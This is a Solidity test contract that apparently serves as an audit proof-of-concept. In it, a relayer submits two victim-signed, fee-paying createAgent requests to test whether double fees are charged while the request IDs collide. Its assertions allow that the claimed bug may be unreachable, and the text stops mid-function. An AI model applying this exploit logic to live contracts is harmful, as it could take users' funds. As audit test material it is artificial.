// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L03_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        address user = vm.addr(0xA11CE);
        address relayer = address(0xBEEF);

        _setup(user);

        _victim(user);
        _attacker(relayer);
        _protocol(blueprint.feeCollectionWalletAddress());

        bytes32 pid = keccak256("proj-l03");
        string memory proposal = "base64Proposal";
        string memory url1 = "https://server1";
        string memory url2 = "https://server2";

        // victim signs two fee-bearing createAgent authorizations:
        // same projectId + same base64Proposal, different serverURLs
        bytes memory sig1 = _sign(pid, proposal, url1);
        bytes memory sig2 = _sign(pid, proposal, url2);

        // relayer submits the first signed, token-paid request
        vm.prank(relayer);
        bytes32 req1 = blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url1, address(mockToken), sig1);
        assertTrue(req1 != bytes32(0), "first request missing");
        assertEq(mockToken.balanceOf(blueprint.feeCollectionWalletAddress()), 100e18, "first fee not collected");

        // relayer submits the second signed, token-paid request in the same block
        bool ok2;
        bytes32 req2;
        vm.prank(relayer);
        try blueprint.createAgentWithTokenWithSig(pid, proposal, address(0), url2, address(mockToken), sig2) returns (
            bytes32 r
        ) {
            ok2 = true;
            req2 = r;
        } catch {}

        // Claimed harmful outcome: both fees are taken (200e18) while the hardcoded
        // index 0 makes the two requestIDs collide, so only one request is finalizable.
        assertTrue(ok2, "claim unreachable: second signed fee-bearing request reverts, fee refunded atomically");
        assertEq(req1, req2, "requestIDs did not collide");
        assertEq(
            mockToken.balanceOf(blueprint.feeCollectionWalletAddress()),
            200e18,
            "double fee not charged for colliding requests"
        );
    }

    function _setup(address user) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(user, 1000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(bytes32 pid, string memory proposal, string memory url) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequest